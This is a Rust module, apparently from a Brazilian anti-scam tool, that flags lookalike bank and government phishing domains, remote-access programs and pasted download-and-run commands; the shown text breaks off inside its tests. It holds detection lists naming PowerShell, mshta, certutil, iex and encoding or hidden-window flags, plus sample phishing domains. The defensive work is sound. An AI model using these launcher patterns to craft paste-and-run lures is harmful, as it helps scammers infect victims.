//! The guard against tricks: does this address, this command, this program look like one of them? All of it is
//! decided here, on this computer, against a short list (`base/oficiais.toml`).
//!
//! It speaks only when the sign is strong, and it never says that something is safe: nobody could.

use std::collections::BTreeSet;
use std::sync::LazyLock;

use reqwest::Url;
use serde::Deserialize;

use crate::data::store::plain;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "lowercase")]
enum Kind {
    Governo,
    Banco,
    Loja,
    Entrega,
}

/// Somebody that tricks pretend to be.
#[derive(Debug, Deserialize)]
struct Who {
    nome: String,
    tipo: Kind,
    /// Its name as it is in an address.
    palavras: Vec<String>,
    /// And in the beginning of the title of its pages.
    titulos: Vec<String>,
    /// The real ones; the first is the one to go to.
    sites: Vec<String>,
    /// Nobody else has this word in an address: not even alone.
    #[serde(default)]
    sozinha: bool,
}

#[derive(Debug, Deserialize)]
struct Known {
    quem: Vec<Who>,
}

/// One that does not read is left out; a test keeps that from happening.
static KNOWN: LazyLock<Vec<Who>> = LazyLock::new(|| {
    toml::from_str::<Known>(include_str!("../../base/oficiais.toml")).map(|known| known.quem).unwrap_or_default()
});

/// The ones that the Central Bank saw that are of who they say (`base/verificados.txt`).
static VERIFIED: LazyLock<BTreeSet<&str>> = LazyLock::new(|| {
    let lines = include_str!("../../base/verificados.txt").lines();
    lines.map(str::trim).filter(|line| !line.is_empty() && !line.starts_with('#')).collect()
});

/// What a trick asks for, in the address: “itau-seguranca”, “nubankfatura”.
const LURES: &[&str] = &[
    "acesso",
    "acessar",
    "acesse",
    "login",
    "logar",
    "entrar",
    "conta",
    "contas",
    "cadastro",
    "recadastro",
    "recadastramento",
    "atualiza",
    "atualizar",
    "atualizacao",
    "atualize",
    "seguranca",
    "seguro",
    "segura",
    "protecao",
    "verifica",
    "verificar",
    "verificacao",
    "verificado",
    "valida",
    "validar",
    "validacao",
    "confirma",
    "confirmar",
    "confirmacao",
    "desbloqueio",
    "desbloquear",
    "bloqueio",
    "bloqueado",
    "liberacao",
    "liberar",
    "token",
    "modulo",
    "suporte",
    "atendimento",
    "sac",
    "central",
    "gerente",
    "pix",
    "fatura",
    "faturas",
    "boleto",
    "boletos",
    "2via",
    "segundavia",
    "pagamento",
    "pagamentos",
    "pagar",
    "taxa",
    "taxas",
    "tributo",
    "multa",
    "premio",
    "premios",
    "premiado",
    "sorteio",
    "brinde",
    "resgate",
    "resgatar",
    "resgata",
    "restituicao",
    "indenizacao",
    "indeniza",
    "consulta",
    "consultar",
    "consulte",
    "emprestimo",
    "alfandega",
    "encomenda",
    "retida",
    "reembolso",
    "estorno",
    "cancelamento",
    "cancelar",
    "contestacao",
    "oficial",
    "verify",
    "signin",
    "secure",
    "security",
    "account",
    "support",
    "update",
    "unlock",
    "wallet",
    "gift",
    "reward",
];
/// What the scams that pretend to be of nobody promise, in Portuguese: “consultaseusvalores.lat”. Two of these in a
/// cheap address, with nothing else in it, are of no one who means well.
const BAITS: &[&str] = &[
    "acesso",
    "acessar",
    "acesse",
    "consulta",
    "consultar",
    "consulte",
    "consultas",
    "valor",
    "valores",
    "saldo",
    "saldos",
    "receber",
    "resgate",
    "resgatar",
    "resgata",
    "liberar",
    "liberacao",
    "credito",
    "emprestimo",
    "indeniza",
    "indenizacao",
    "restituicao",
    "beneficio",
    "beneficios",
    "auxilio",
    "dinheiro",
    "atendimento",
    "verificacao",
    "verificado",
    "verifica",
    "analise",
    "processo",
    "seguro",
    "segura",
    "oficial",
    "suporte",
    "pagamento",
    "pix",
    "cpf",
    "cnpj",
    "mei",
    "divida",
    "dividas",
    "desenrola",
    "premio",
    "regulariza",
    "regularizar",
    "regularizacao",
    "taxa",
    "multa",
    "gov",
    "caixa",
    "cax",
    "cx",
    "pesquisa",
    "opcoes",
    "disponivel",
    "disponiveis",
    "aprovado",
];
/// And what goes along with them.
const ALONG: &[&str] = &[
    "rapida",
    "rapido",
    "facil",
    "agil",
    "agora",
    "aqui",
    "hoje",
    "ja",
    "certo",
    "certa",
    "bem",
    "simples",
    "conecta",
    "ambiente",
    "centro",
    "central",
    "ponto",
    "painel",
    "guia",
    "informacoes",
    "info",
    "dados",
    "finalizar",
    "etapa",
    "programa",
    "servico",
    "servicos",
    "sistema",
    "solicitacao",
    "status",
    "resultado",
    "final",
    "novo",
    "todos",
    "nacional",
    "federal",
    "cidadao",
    "publico",
    "publica",
    "vip",
    "plus",
    "mais",
    "tudo",
    "suas",
    "das",
    "dos",
    "em",
    "na",
    "no",
    "para",
    "com",
    "s",
];
/// And what only goes along: alone, it says nothing.
const FILLERS: &[&str] = &[
    "br", "bra", "brasil", "brazil", "app", "apps", "web", "net", "online", "digital", "portal", "site", "www", "meu",
    "minha", "meus", "seu", "sua", "seus", "novo", "nova", "cliente", "clientes", "banco", "bank", "banking",
    "internet", "cartao", "cartoes", "card", "gov", "para", "empresa", "empresas", "com", "pt", "pf", "pj", "e", "de",
    "do", "da", "o", "a", "id",
];
/// What false shops promise: “magalu-saldao”.
const SALES: &[&str] = &[
    "promo",
    "promocao",
    "promocoes",
    "oferta",
    "ofertas",
    "saldao",
    "liquidacao",
    "liquida",
    "black",
    "blackfriday",
    "desconto",
    "descontos",
    "outlet",
    "queima",
    "relampago",
    "imperdivel",
    "imperdiveis",
];
/// Names that are like the known ones, and are of somebody else, or of the same company in another language.
const COUSINS: &[&str] = &["mercadolibre", "correos", "correo", "correio", "pagoseguro", "it4u"];
/// Endings that cost almost nothing, and that the real ones do not use: most of the scams that were looked at
/// have one of them.
const CHEAP: &[&str] = &[
    "online", "site", "shop", "store", "xyz", "top", "click", "link", "live", "icu", "vip", "fun", "lol", "sbs", "cfd",
    "cyou", "bond", "buzz", "monster", "quest", "beauty", "website", "space", "rest", "pw", "tk", "ml", "ga", "cf",
    "gq", "cc", "lat", "tech", "digital", "delivery", "win", "loan", "skin", "autos", "hair", "makeup", "mom", "today",
];
/// Where anybody puts a page for free, and the name before it is of who made it.
const HOSTS: &[&str] = &[
    "vercel.app",
    "netlify.app",
    "pages.dev",
    "workers.dev",
    "web.app",
    "firebaseapp.com",
    "github.io",
    "gitlab.io",
    "onrender.com",
    "herokuapp.com",
    "glitch.me",
    "replit.app",
    "repl.co",
    "lovable.app",
    "framer.app",
    "framer.website",
    "webflow.io",
    "wixsite.com",
    "weebly.com",
    "blogspot.com",
    "carrd.co",
    "square.site",
    "godaddysites.com",
    "myshopify.com",
    "000webhostapp.com",
    "dreamhosters.com",
    "duckdns.org",
    "ngrok.io",
    "ngrok-free.app",
    "trycloudflare.com",
    "azurewebsites.net",
    "r2.dev",
];
/// Who learns to make sites makes one like the ones they know, and says so.
const STUDIES: &[&str] = &[
    "clone",
    "clones",
    "demo",
    "teste",
    "test",
    "projeto",
    "project",
    "portfolio",
    "landing",
    "curso",
    "estudo",
    "study",
    "challenge",
    "desafio",
    "redesign",
    "replica",
    "copia",
    "copy",
    "ui",
    "ux",
    "frontend",
    "front",
    "react",
    "tailwind",
    "css",
    "html",
    "figma",
    "api",
    "docs",
    "blog",
];
/// Another page is shown inside these, and the address says which.
const THROUGH: &[&str] = &["translate.goog", "cdn.ampproject.org", "archive.org"];
/// Of titles that talk about somebody, and do not pretend to be them.
const TALKS_ABOUT: &[&str] = &[
    "como",
    "veja",
    "saiba",
    "entenda",
    "confira",
    "descubra",
    "aprenda",
    "passo",
    "guia",
    "dicas",
    "dica",
    "noticias",
    "noticia",
    "blog",
    "sobre",
    "reclamacao",
    "reclamacoes",
    "reclame",
    "vagas",
    "wikipedia",
    "pesquisa",
    "search",
    "review",
    "telefone",
    "o que",
    "quem",
    "quando",
    "qual",
    "vale a pena",
    "golpe",
    "golpes",
    "tutorial",
    "curso",
    "clone",
    "download",
    "baixar",
    "promocoes",
    "cupom",
    "cupons",
    "acoes",
    "youtube",
    "instagram",
    "facebook",
];

/// Somebody may be trying to trick the person.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Danger {
    /// A page that pretends to be of somebody else.
    Page {
        /// Where they are: `itau-acesso.xyz`.
        host: String,
        /// Who it pretends to be, and the address of the real one.
        who: String,
        real: String,
        is_government: bool,
    },
    /// One that pretends to be of nobody: a cheap address made only of what scams promise.
    Bait { host: String },
    /// What is copied is a command that brings a program and runs it, and they are about to paste it.
    Command,
    /// Somebody else can use this computer with it.
    Remote { program: String },
    /// And it is open while they are in their bank.
    Watched { program: String, bank: String },
}

impl Danger {
    /// What is kept when they do not want to hear of it again, as they see it in the settings. Only sites have dots.
    #[must_use]
    pub fn key(&self) -> String {
        match self {
            Self::Page { host, .. } | Self::Bait { host } => host.clone(),
            Self::Command => "comandos copiados".to_owned(),
            Self::Remote { program } => program.clone(),
            Self::Watched { program, .. } => format!("banco com o {program} aberto"),
        }
    }

    /// What the character says.
    #[must_use]
    pub fn in_words(&self) -> String {
        match self {
            Self::Page { host, is_government: true, .. } => {
                let host = in_sight(host);
                format!("Cuidado: {host} não é do governo. Os sites de verdade terminam em .gov.br.")
            }
            Self::Page { who, real, .. } => {
                format!("Cuidado: este site parece {who}, mas o endereço não é o oficial. O de verdade é {real}.")
            }
            Self::Bait { host } => {
                let host = in_sight(host);
                format!("Cuidado: {host} é o tipo de endereço que golpes usam. Não ponha CPF nem senha, e não pague nada aqui sem ter certeza de quem é.")
            }
            Self::Command => "Cuidado: o que está copiado é um comando que baixa e roda um programa. Site de verdade não pede isso. Não cole aí.".to_owned(),
            Self::Remote { program } => {
                format!("O {program} deixa outra pessoa mexer neste computador. Banco e suporte de verdade não pedem isso por mensagem nem por telefone.")
            }
            Self::Watched { program, bank } => {
                format!("O {program} está aberto: quem estiver conectado vê esta página ({bank}). Se alguém pediu para você entrar aqui, pode ser golpe.")
            }
        }
    }

    /// Where the real one is, to be opened instead.
    #[must_use]
    pub fn real(&self) -> Option<String> {
        match self {
            Self::Page { real, is_government: true, .. } => Some(format!("https://www.{real}/pt-br")),
            Self::Page { real, .. } => Some(format!("https://www.{real}")),
            _ => None,
        }
    }
}

/// What fits in the balloon. Of a long one, the end: it says whose it is, and tricks count on nobody getting there.
fn in_sight(host: &str) -> String {
    const MOST: usize = 40;
    let letters = host.chars().count();
    if letters <= MOST {
        host.to_owned()
    } else {
        format!("…{}", host.chars().skip(letters - MOST).collect::<String>())
    }
}

/// The name of who owns it, and what comes before and after: `conta` · `itau` · `com.br`.
struct Name {
    before: Vec<String>,
    own: String,
    ending: String,
    /// Somebody's page in a place that gives them for free.
    is_free: bool,
}

fn parted(host: &str) -> Option<Name> {
    const SECOND: &[&str] = &[
        "com", "net", "org", "gov", "edu", "mil", "jus", "leg", "mp", "co", "gob", "ac", "art", "blog", "eco", "emp",
        "ind", "inf", "app", "dev", "log", "med", "adv", "srv", "tur", "tv", "vet", "nom", "ong", "social", "b",
        "coop",
    ];
    let parts: Vec<&str> = host.split('.').filter(|part| !part.is_empty()).collect();
    if parts.len() < 2 {
        return None;
    }
    let free = HOSTS.iter().find(|free| host.strip_suffix(**free).is_some_and(|before| before.ends_with('.')));
    let last = parts[parts.len() - 1];
    let after = match free {
        Some(free) => free.split('.').count(),
        None if parts.len() > 2 && last.len() == 2 && SECOND.contains(&parts[parts.len() - 2]) => 2,
        None => 1,
    };
    let at = parts.len().checked_sub(after + 1)?;
    Some(Name {
        before: parts[..at].iter().map(|part| (*part).to_owned()).collect(),
        own: parts[at].to_owned(),
        ending: parts[at + 1..].join("."),
        is_free: free.is_some(),
    })
}

/// What browsers show, `itau.com.br/conta`, or a whole address. Nothing if it is not one: words that somebody is
/// looking for, a page of the browser itself, a computer of this house.
#[must_use]
pub fn host_of(address: &str) -> Option<String> {
    let address = address.trim();
    if address.is_empty() || address.contains(char::is_whitespace) {
        return None;
    }
    let whole = if address.contains("://") { address.to_owned() } else { format!("http://{address}") };
    let url = Url::parse(&whole).ok().filter(|url| matches!(url.scheme(), "http" | "https"))?;
    let host = url.domain()?.trim_end_matches('.').to_lowercase();
    let is_of_this_house = !host.contains('.') || host.ends_with(".local") || host.ends_with(".internal");
    (!is_of_this_house).then(|| host.strip_prefix("www.").map_or(host.clone(), str::to_owned))
}

fn is_of(host: &str, site: &str) -> bool {
    host == site || host.strip_suffix(site).is_some_and(|before| before.ends_with('.'))
}

/// The bank before the government: `caixa.gov.br` is of both.
fn real_one(host: &str) -> Option<&'static Who> {
    let longest = |who: &&Who| who.sites.iter().filter(|site| is_of(host, site)).map(String::len).max();
    KNOWN.iter().filter(|who| longest(who).is_some()).max_by_key(longest)
}

/// `.gov.br` and the like are given only to who they say; `.itau` and `.bradesco`, only to them.
fn is_given_only_to_them(host: &str) -> bool {
    const ONLY: &[&str] = &["gov.br", "jus.br", "leg.br", "mil.br", "mp.br", "edu.br", "b.br", "gov", "edu", "mil"];
    let last = host.rsplit('.').next().unwrap_or_default();
    ONLY.iter().any(|ending| is_of(host, ending))
        || KNOWN.iter().any(|who| who.palavras.iter().any(|word| word == last))
}

/// `1tau`, `nub4nk`, and letters of other alphabets that look like ours, as they are read.
fn as_read(word: &str) -> String {
    let word: String = word
        .chars()
        .map(|c| match c {
            '0' | 'о' | 'ο' => 'o',
            '1' | 'ı' | 'і' | 'ι' | 'ӏ' => 'i',
            '3' | 'е' | 'ε' => 'e',
            '4' | 'а' | 'α' => 'a',
            '5' | 'ѕ' => 's',
            '7' | 'т' | 'τ' => 't',
            '8' => 'b',
            'с' => 'c',
            'р' | 'ρ' => 'p',
            'у' => 'y',
            'х' => 'x',
            'ո' => 'n',
            'κ' | 'к' => 'k',
            'υ' => 'u',
            other => other,
        })
        .collect();
    word.replace("rn", "m").replace("vv", "w")
}

/// One letter too many, too few, changed, or two in each other's place.
fn is_one_letter_away(one: &str, other: &str) -> bool {
    let (one, other): (Vec<char>, Vec<char>) = (one.chars().collect(), other.chars().collect());
    if one == other || one.len().abs_diff(other.len()) > 1 {
        return false;
    }
    let same = one.iter().zip(&other).take_while(|(a, b)| a == b).count();
    let (one, other) = (&one[same..], &other[same..]);
    match one.len().cmp(&other.len()) {
        std::cmp::Ordering::Less => *one == other[1..],
        std::cmp::Ordering::Greater => one[1..] == *other,
        std::cmp::Ordering::Equal => {
            one[1..] == other[1..]
                || (one.len() > 1 && one[0] == other[1] && one[1] == other[0] && one[2..] == other[2..])
        }
    }
}

/// How many of the first words are in it, at most, when it can be cut whole into these and the others: “seuitau” cannot.
fn cut_into(text: &str, count: &[&str], others: &[&[&str]]) -> Option<usize> {
    // From each place to the end. Longer than this, nobody made it to be read.
    if !text.is_ascii() || text.len() > 48 {
        return None;
    }
    let mut best: Vec<Option<usize>> = vec![None; text.len() + 1];
    best[text.len()] = Some(0);
    for at in (0..text.len()).rev() {
        let rest = &text[at..];
        let after = |word: &&&str| if rest.starts_with(**word) { best[at + word.len()] } else { None };
        let counted = count.iter().filter_map(|word| after(&word)).max().map(|more| more + 1);
        let along = others.iter().flat_map(|words| words.iter()).filter_map(|word| after(&word)).max();
        let digit = rest.as_bytes()[0].is_ascii_digit().then(|| best[at + 1]).flatten();
        best[at] = [counted, along, digit].into_iter().flatten().max();
    }
    best[0]
}

fn is_a_bait(name: &Name) -> bool {
    let own = Label::new(&name.own);
    let is_cheap = CHEAP.contains(&name.ending.as_str()) || name.is_free;
    is_cheap && own.whole.len() <= 40 && cut_into(&own.whole, BAITS, &[ALONG, FILLERS]).is_some_and(|baits| baits >= 2)
}

/// Is it made only of words that are known, and at least one of them is a lure?
fn is_all_lure(text: &str, also: &[&str]) -> bool {
    let lures = [LURES, also].concat();
    cut_into(text, &lures, &[FILLERS]).is_some_and(|lures| lures > 0)
}

struct Label {
    /// “itau”, “acesso”.
    words: Vec<String>,
    /// “itauacesso”.
    whole: String,
}

impl Label {
    fn new(label: &str) -> Self {
        // `xn--ita-boa` is “itaú”.
        let shown = Url::parse(&format!("http://{label}.com")).ok().and_then(|url| url.domain().map(unicode_of));
        let shown = shown.unwrap_or_else(|| label.to_owned());
        let words: Vec<String> = shown.split(['-', '_']).map(plain).filter(|word| !word.is_empty()).collect();
        Self { whole: words.concat(), words }
    }

    fn has(&self, words: &[&str]) -> bool {
        self.words.iter().any(|word| words.contains(&word.as_str()))
    }

    /// The name is there as a word, and not inside another: “itau-acesso”, “caixa-economica”.
    fn names(&self, name: &str) -> bool {
        (0..self.words.len()).any(|from| (from + 1..=self.words.len()).any(|to| self.words[from..to].concat() == name))
    }

    /// The name and lures, without anything between them: “itauacesso”, “meunubankfatura”.
    fn is_glued(&self, name: &str, also: &[&str]) -> bool {
        self.whole.match_indices(name).any(|(at, _)| {
            let (before, after) = (&self.whole[..at], &self.whole[at + name.len()..]);
            !(before.is_empty() && after.is_empty()) && is_all_lure(&format!("{before}{after}"), also)
        })
    }
}

/// `xn--…` as the letters it stands for.
fn unicode_of(host: &str) -> String {
    host.trim_end_matches(".com")
        .split('.')
        .map(|part| part.strip_prefix("xn--").and_then(unpuny).unwrap_or_else(|| part.to_owned()))
        .collect::<Vec<_>>()
        .join(".")
}

/// RFC 3492, only to read.
fn unpuny(text: &str) -> Option<String> {
    let (mut out, rest): (Vec<char>, &str) = match text.rsplit_once('-') {
        Some((plain, rest)) => (plain.chars().collect(), rest),
        None => (Vec::new(), text),
    };
    let (mut n, mut i, mut bias) = (128_u32, 0_u32, 72_u32);
    let mut digits = rest.chars();
    let mut is_first = true;
    while !digits.as_str().is_empty() {
        let (before, mut weight, mut k) = (i, 1_u32, 36_u32);
        loop {
            let digit = match digits.next()? {
                c @ 'a'..='z' => c as u32 - 'a' as u32,
                c @ '0'..='9' => c as u32 - '0' as u32 + 26,
                _ => return None,
            };
            i = i.checked_add(digit.checked_mul(weight)?)?;
            let t = k.saturating_sub(bias).clamp(1, 26);
            if digit < t {
                break;
            }
            weight = weight.checked_mul(36 - t)?;
            k += 36;
        }
        let count = out.len() as u32 + 1;
        let mut delta = if is_first { (i - before) / 700 } else { (i - before) / 2 };
        is_first = false;
        delta += delta / count;
        let mut k = 0;
        while delta > 455 {
            delta /= 35;
            k += 36;
        }
        bias = k + 36 * delta / (delta + 38);
        n = n.checked_add(i / count)?;
        i %= count;
        out.insert(i as usize, char::from_u32(n)?);
        i += 1;
    }
    Some(out.into_iter().collect())
}

/// The real address is in it, and it goes on: `itau.com.br.acesso.xyz`, `www-itau-com-br.xyz`.
fn wears_the_address_of(host: &str, who: &Who) -> bool {
    who.sites.iter().any(|site| {
        let with_dashes = site.replace('.', "-");
        [site, &with_dashes].into_iter().any(|site| {
            host.match_indices(site.as_str()).any(|(at, _)| {
                let begins = at == 0 || matches!(host.as_bytes()[at - 1], b'.' | b'-');
                let after = &host[at + site.len()..];
                // “seguros-santander.com.mx” only has a country after it.
                let is_a_country = after.len() == 3 && after.starts_with('.');
                begins && after.starts_with(['.', '-']) && !is_a_country
            })
        })
    })
}

fn pretends_to_be(host: &str, name: &Name, title: &str, who: &Who) -> bool {
    let ends_cheaply = CHEAP.contains(&name.ending.as_str());
    // “amazon.com.au”: these names are theirs in the whole world, where an address has to be paid for.
    let is_abroad = !ends_cheaply && !name.is_free && who.palavras.contains(&name.own);
    if is_abroad || COUSINS.contains(&name.own.as_str()) {
        return false;
    }
    if wears_the_address_of(host, who) {
        return true;
    }
    let own = Label::new(&name.own);
    let is_of_a_student = name.is_free && own.has(STUDIES);
    let sells = who.tipo == Kind::Loja;
    let by_name = who.palavras.iter().any(|word| {
        if who.sozinha && word.len() >= 9 && own.whole.contains(word.as_str()) {
            return true;
        }
        let is_named = own.names(word);
        if is_named && !is_of_a_student {
            // In a place for free, a shop's name is mostly of who sells there or learns with it.
            let is_cheap = ends_cheaply || (name.is_free && who.tipo != Kind::Loja);
            if who.sozinha || is_cheap || own.has(LURES) || (sells && own.has(SALES)) {
                return true;
            }
        }
        if own.is_glued(word, if sells { SALES } else { &[] }) && !is_of_a_student {
            return true;
        }
        // Another one with its name in front: `itau.acesso-seguro.xyz`. Many who work for a bank have it there too.
        let in_front = name
            .before
            .iter()
            .map(|label| Label::new(label))
            .any(|label| label.names(word) || label.is_glued(word, &[]));
        if in_front && (ends_cheaply || (is_all_lure(&own.whole, &[]))) {
            return true;
        }
        // Written with other letters, that look like the real ones.
        let is_disguised = |written: &String| written != word && word.len() >= 4 && as_read(written) == *word;
        if own.words.iter().chain([&own.whole]).any(is_disguised) {
            return true;
        }
        word.len() >= 8 && is_one_letter_away(&own.whole, word)
    });
    by_name || ((ends_cheaply || name.is_free) && !is_of_a_student && is_titled_as(title, who))
}

/// The title is what the real one would say, and not an article about it.
fn is_titled_as(title: &str, who: &Who) -> bool {
    let is_short = title.chars().count() <= 60;
    let title = plain(title);
    let talks = TALKS_ABOUT.iter().any(|word| format!(" {title} ").contains(&format!(" {word} ")));
    let begins = who.titulos.iter().any(|name| {
        let name = plain(name);
        title.strip_prefix(&name).is_some_and(|rest| {
            // “Nubank”, “Nubank | Acesse sua conta”: nothing else, or a lure.
            rest.is_empty() || (rest.starts_with(' ') && rest.split(' ').any(|word| LURES.contains(&word)))
        })
    });
    is_short && begins && !talks
}

/// A page: its address as the browser shows it, and its title.
#[must_use]
pub fn of_page(address: &str, title: &str) -> Option<Danger> {
    let host = host_of(address)?;
    let is_verified = VERIFIED.iter().any(|site| is_of(&host, site));
    if is_verified
        || real_one(&host).is_some()
        || is_given_only_to_them(&host)
        || THROUGH.iter().any(|site| is_of(&host, site))
    {
        return None;
    }
    let name = parted(&host)?;
    let Some(who) = KNOWN.iter().find(|who| pretends_to_be(&host, &name, title, who)) else {
        return is_a_bait(&name).then_some(Danger::Bait { host });
    };
    Some(Danger::Page {
        host,
        who: match who.tipo {
            Kind::Governo => "o governo".to_owned(),
            Kind::Entrega => "os Correios".to_owned(),
            _ if matches!(who.nome.as_str(), "Caixa" | "Serasa" | "Shopee" | "Amazon" | "Netflix" | "Casas Bahia") => {
                format!("a {}", who.nome)
            }
            _ => format!("o {}", who.nome),
        },
        real: who.sites[0].clone(),
        is_government: who.tipo == Kind::Governo,
    })
}

/// The bank this page is of, if it is really of one.
#[must_use]
pub fn bank_of(address: &str) -> Option<String> {
    let host = host_of(address)?;
    real_one(&host).filter(|who| who.tipo == Kind::Banco).map(|who| who.nome.clone())
}

/// A program with which somebody far away uses this computer: its name, by its file.
#[must_use]
pub fn remote_program(app: &str) -> Option<&'static str> {
    const PROGRAMS: &[(&str, &str)] = &[
        ("anydesk", "AnyDesk"),
        ("teamviewer", "TeamViewer"),
        ("teamviewerqs", "TeamViewer"),
        ("rustdesk", "RustDesk"),
        ("quickassist", "Assistência Rápida"),
        ("ultraviewer_desktop", "UltraViewer"),
        ("supremo", "Supremo"),
        ("aeroadmin", "AeroAdmin"),
        ("aa_v3", "Ammyy Admin"),
        ("alpemix", "Alpemix"),
        ("hoptodesk", "HopToDesk"),
        ("screenconnect.windowsclient", "ScreenConnect"),
    ];
    let app = app.to_lowercase();
    // “AnyDesk (1)”, as a second download is called.
    let app = app.split([' ', '(']).next().unwrap_or_default();
    PROGRAMS.iter().find(|(file, _)| *file == app).map(|(_, name)| *name)
}

/// Where what is copied is about to be pasted.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Into {
    /// “Executar”, of the Windows key and R. Who works with commands does not use it for them.
    Run,
    /// A terminal, where people who know what they do paste commands every day.
    Terminal,
}

/// Is this a command that brings something from the internet and runs it?
#[must_use]
pub fn is_a_trap(copied: &str, into: Into) -> bool {
    const RUNS: &[&str] = &[
        "powershell",
        "pwsh",
        "mshta",
        "cmd",
        "msiexec",
        "rundll32",
        "regsvr32",
        "wscript",
        "cscript",
        "bitsadmin",
        "certutil",
        "curl",
        "conhost",
        "forfiles",
        "wmic",
        "iex",
        "invoke-expression",
    ];
    const HIDES: &[&str] =
        &["-enc", "-ec ", "-e ", "-w h", "-w 1", "-windowstyle h", "-windowstyle 1", "frombase64", "-nop ", "/min"];
    // What it leaves in sight, in the end of the line, so that nobody sees the rest.
    const COVERS: &[&str] =
        &["captcha", "robot", "robô", "human", "cloudflare", "verific", "ray id", "guid:", "identifica"];
    let copied = copied.trim().to_lowercase();
    if copied.is_empty() || copied.len() > 8000 {
        return false;
    }
    let first = copied.split([' ', '"', '\'', ',', ';']).find(|part| !part.is_empty()).unwrap_or_default();
    let first = first.rsplit(['\\', '/']).next().unwrap_or_default().trim_end_matches(".exe");
    let runs = RUNS.iter().any(|program| {
        first == *program
            || copied.contains(&format!("{program}.exe"))
            || copied.contains(&format!("| {program}"))
            || copied.contains(&format!("|{program}"))
    });
    let brings = ["http:", "https:", "hxxp", "\\\\", "://"].iter().any(|sign| copied.contains(sign))
        || ["invoke-restmethod", "invoke-webrequest", "downloadstring", "irm ", "iwr "]
            .iter()
            .any(|sign| copied.contains(sign));
    let hides = HIDES.iter().any(|sign| copied.contains(sign));
    let covers = COVERS.iter().any(|sign| copied.contains(sign));
    match into {
        Into::Run => runs && (brings || hides || covers),
        Into::Terminal => {
            runs && (brings || hides)
                && (covers || copied.contains("-w h") || copied.contains("-windowstyle h") || copied.contains("mshta"))
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn who(address: &str, title: &str) -> Option<String> {
        match of_page(address, title) {
            Some(Danger::Page { real, .. }) => Some(real),
            Some(Danger::Bait { .. }) => Some("ninguem".into()),
            Some(other) => panic!("{other:?}"),
            None => None,
        }
    }

    #[test]
    fn the_list_reads_and_is_whole() {
        assert!(KNOWN.len() > 20);
        for one in KNOWN.iter() {
            assert!(!one.sites.is_empty() && !one.palavras.is_empty() && !one.titulos.is_empty(), "{}", one.nome);
            for word in &one.palavras {
                assert_eq!(*word, plain(word).replace(' ', ""), "as it is in an address");
            }
            for site in &one.sites {
                assert_eq!(host_of(site).as_ref(), Some(site), "{site}");
                assert_eq!(of_page(site, &one.titulos[0]), None, "the real one: {site}");
            }
        }
    }

    #[test]
    fn who_pretends_to_be_a_bank_is_seen() {
        for (address, real) in [
            ("itau-seguro.xyz/entrar", "itau.com.br"),
            ("https://www.itau.com.br.acesso-cliente.top/conta?id=1", "itau.com.br"),
            ("www-itau-com-br.club", "itau.com.br"),
            ("1tau.com", "itau.com.br"),
            ("bradesco-atualizacao.com", "bradesco.com.br"),
            ("bradescoo.com.br", "bradesco.com.br"),
            ("meunubankfatura.com.br", "nubank.com.br"),
            ("nub4nk.com.br", "nubank.com.br"),
            ("nubank.vercel.app", "nubank.com.br"),
            ("santander.acesso-seguro.com", "santander.com.br"),
            ("caixatem-liberacao.com", "caixa.gov.br"),
            ("cartaobb.site", "bb.com.br"),
            ("crefisa.online", "crefisa.com.br"),
            ("correios-taxa.com", "correios.com.br"),
            ("shopee-premio.shop", "shopee.com.br"),
            ("magalu-promocoes.com", "magazineluiza.com.br"),
            ("ofertasmagalu.com", "magazineluiza.com.br"),
            ("bradesco.suporteparaempresas.com", "bradesco.com.br"),
            // “itаu”, with an “а” that is not ours.
            ("xn--itu-7cd.com", "itau.com.br"),
            ("xn--ita-boa.online", "itau.com.br"),
        ] {
            assert_eq!(who(address, "").as_deref(), Some(real), "{address}");
        }
    }

    #[test]
    fn who_pretends_to_be_the_government_is_seen() {
        // Of a report on real ones, from the second half of 2026.
        for address in [
            "valoresareceberbcbseguro.com",
            "valoresareceber-bcb-br.site",
            "valoresareceberr-bcb-br.vercel.app",
            "consulta-valoresareceber.sbs",
            "valoresarecebergov-meusaldott.vercel.app",
            "gov-br.acesso.site",
            "gov.br.regularizar.com",
            "receitafederal-regularize.com",
        ] {
            let Some(danger) = of_page(address, "") else { panic!("{address}") };
            assert!(danger.in_words().contains(".gov.br"), "{address}");
        }
        let long = "gov.br.acesso.consulta.cidadao.valores.receber.portal.exemplo.site";
        let said = of_page(long, "").map(|danger| danger.in_words()).unwrap_or_default();
        assert!(said.contains("portal.exemplo.site não é") && !said.contains("gov.br.acesso"), "{said}");
        // Nothing in the address says it: the title does.
        assert!(who("portaldoacesso.online", "gov.br - Acesse sua conta").is_some());
        assert!(who("gov-nine-zeta.vercel.app", "Valores a Receber").is_some());
        assert_eq!(who("portaldoacesso.com.br", "Portal do Acesso"), None);
        // And some pretend to be of nobody.
        for address in ["consultaseusvalores.lat", "acessecaxseguro.online", "consultaoficial04.dreamhosters.com"] {
            assert_eq!(who(address, "").as_deref(), Some("ninguem"), "{address}");
        }
    }

    #[test]
    fn a_common_day_has_no_warning() {
        for (address, title) in [
            ("itau.com.br/conta", "Itaú"),
            ("banco.bradesco/html/classic", "Bradesco"),
            ("internetbanking.caixa.gov.br", "Internet Banking CAIXA"),
            ("acesso.gov.br", "gov.br - Acesse sua conta"),
            ("detran.sp.gov.br", "Detran.SP"),
            // They work for the bank, or write about it.
            ("santander.gupy.io/jobs/1", "Santander - Vagas"),
            ("itau.gupy.io", "Itaú"),
            ("nubank.zendesk.com", "Nubank"),
            ("reclameaqui.com.br/empresa/nubank", "Nubank - Reclame Aqui"),
            ("g1.globo.com/economia", "Valores a receber: veja como consultar"),
            ("google.com/search?q=itau", "itau login - Pesquisa Google"),
            ("pt.wikipedia.org/wiki/Bradesco", "Bradesco – Wikipédia, a enciclopédia livre"),
            ("blogdodinheiro.online", "Nubank: como desbloquear o cartão"),
            // The same ones, somewhere else.
            ("amazon.com.au", "Amazon.com.au"),
            ("mercadolibre.com.mx", "Mercado Libre México"),
            ("santander.com.mx", "Santander"),
            ("seguros-santander.com.mx", "Santander"),
            ("correos.es", "Correos"),
            // Words of every day, and names of other things.
            ("caixadeferramentas.com.br", "Caixa de Ferramentas"),
            ("intermedica.com.br", ""),
            ("correio24horas.com.br", "Correio 24 horas"),
            ("santander.es", "Ayuntamiento de Santander"),
            ("itaucultural.org.br", "Itaú Cultural"),
            ("receitafacil.com.br", "Receitas fáceis"),
            ("consultamedica.online", "Consulta médica"),
            // Who learns to make sites.
